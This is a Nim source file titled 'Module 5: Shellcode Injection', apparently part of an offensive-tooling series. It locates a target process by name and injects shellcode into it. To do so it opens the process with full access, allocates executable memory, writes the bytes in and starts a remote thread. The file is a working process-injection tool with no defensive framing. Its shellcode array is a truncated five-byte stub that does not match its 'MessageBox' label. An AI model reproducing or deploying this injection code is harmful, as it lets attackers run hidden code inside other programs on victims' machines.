# ============================================================================
# MODULE 5 : SHELLCODE INJECTION
# ============================================================================

import winim/lean
import strutils

# Shellcode exemple (MessageBox)
const SHELLCODE = [
  byte 0xfc, 0x48, 0x83, 0xe4, 0xf0
]

proc findProcessPID(processName: string): DWORD =
  let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
  var pe: PROCESSENTRY32
  pe.dwSize = sizeof(PROCESSENTRY32).DWORD
  var foundPID: DWORD = 0
  
  if Process32First(snapshot, addr pe) != 0:
    while true:
      let exeName = $cast[cstring](addr pe.szExeFile[0])
      if exeName.toLowerAscii() == processName.toLowerAscii():
        foundPID = pe.th32ProcessID
        break
      if Process32Next(snapshot, addr pe) == 0:
        break
  
  CloseHandle(snapshot)
  return foundPID

proc injectShellcode(targetPID: DWORD): bool =
  echo "[*] Target PID: ", targetPID
  
  let hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, targetPID)
  if hProcess == 0:
    echo "[-] Failed to open process"
    return false
  
  let remoteMem = VirtualAllocEx(
    hProcess, nil,
    SIZE_T(len(SHELLCODE)),
    MEM_COMMIT or MEM_RESERVE,
    PAGE_EXECUTE_READWRITE
  )
  
  if remoteMem == nil:
    echo "[-] Failed to allocate memory"
    CloseHandle(hProcess)
    return false
  
  var written: SIZE_T
  WriteProcessMemory(hProcess, remoteMem, unsafeAddr SHELLCODE[0], SIZE_T(len(SHELLCODE)), addr written)
  
  var threadId: DWORD
  let hThread = CreateRemoteThread(hProcess, nil, 0, cast[LPTHREAD_START_ROUTINE](remoteMem), nil, 0, addr threadId)
  
  WaitForSingleObject(hThread, INFINITE)
  CloseHandle(hThread)
  CloseHandle(hProcess)
  
  echo "[+] Shellcode executed!"
  return true

when isMainModule:
  echo "\n=== Shellcode Injection ===\n"
  stdout.write("Target process: ")
  let processName = readLine(stdin)
  
  let pid = findProcessPID(processName)
  if pid == 0:
    echo "[-] Process not found"
  else:
    echo "[+] Found PID: ", pid
    discard injectShellcode(pid)
